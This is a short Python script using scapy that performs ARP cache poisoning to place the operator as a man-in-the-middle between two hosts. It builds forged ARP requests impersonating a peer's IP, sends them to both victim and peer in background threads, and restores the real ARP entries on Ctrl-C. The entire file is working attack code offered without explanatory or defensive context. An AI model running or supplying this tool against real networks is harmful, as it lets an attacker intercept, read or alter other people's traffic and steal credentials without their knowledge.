import time
import threading
from scapy.all import Ether, ARP, sendp, conf, get_if_hwaddr


def _poison_pkt(dst_mac, src_ip, dst_ip, iface):
    """ARP request claiming to be src_ip -> reliably updates Linux caches."""
    my_mac = get_if_hwaddr(iface)
    return Ether(dst=dst_mac, src=my_mac) / ARP(
        op=1, hwsrc=my_mac, psrc=src_ip,
        hwdst="00:00:00:00:00:00", pdst=dst_ip)


def poison_arp(victim_ip, victim_mac, spoof_ip, iface=None,
               interval=2.0, count=None, stop_event: threading.Event | None = None):
    iface = iface or conf.iface
    pkt = _poison_pkt(victim_mac, spoof_ip, victim_ip, iface)
    i = 0
    while count is None or i < count:
        if stop_event and stop_event.is_set():
            break
        sendp(pkt, iface=iface, verbose=False)
        i += 1
        time.sleep(interval)


def restore_arp(victim_ip, victim_mac, real_ip, real_mac, iface=None, count=5):
    iface = iface or conf.iface
    pkt = Ether(dst=victim_mac) / ARP(
        op=2, hwsrc=real_mac, psrc=real_ip, pdst=victim_ip)
    sendp(pkt, iface=iface, count=count, inter=0.2, verbose=False)


def mitm_two_way(victim_ip, victim_mac, peer_ip, peer_mac,
                 iface=None, interval=2.0):
    iface = iface or conf.iface
    stop = threading.Event()

    t1 = threading.Thread(
        target=poison_arp, args=(victim_ip, victim_mac, peer_ip),
        kwargs=dict(iface=iface, interval=interval, stop_event=stop), daemon=True)
    t2 = threading.Thread(
        target=poison_arp, args=(peer_ip, peer_mac, victim_ip),
        kwargs=dict(iface=iface, interval=interval, stop_event=stop), daemon=True)
    t1.start(); t2.start()
    print(f"[*] MITM {victim_ip} <-> {peer_ip} active. Ctrl-C to stop.")
    try:
        while True:
            time.sleep(1)
    except KeyboardInterrupt:
        print("\n[*] Restoring ARP...")
        stop.set()
        restore_arp(victim_ip, victim_mac, peer_ip, peer_mac, iface)
        restore_arp(peer_ip, peer_mac, victim_ip, victim_mac, iface)
        print("[+] ARP restored.")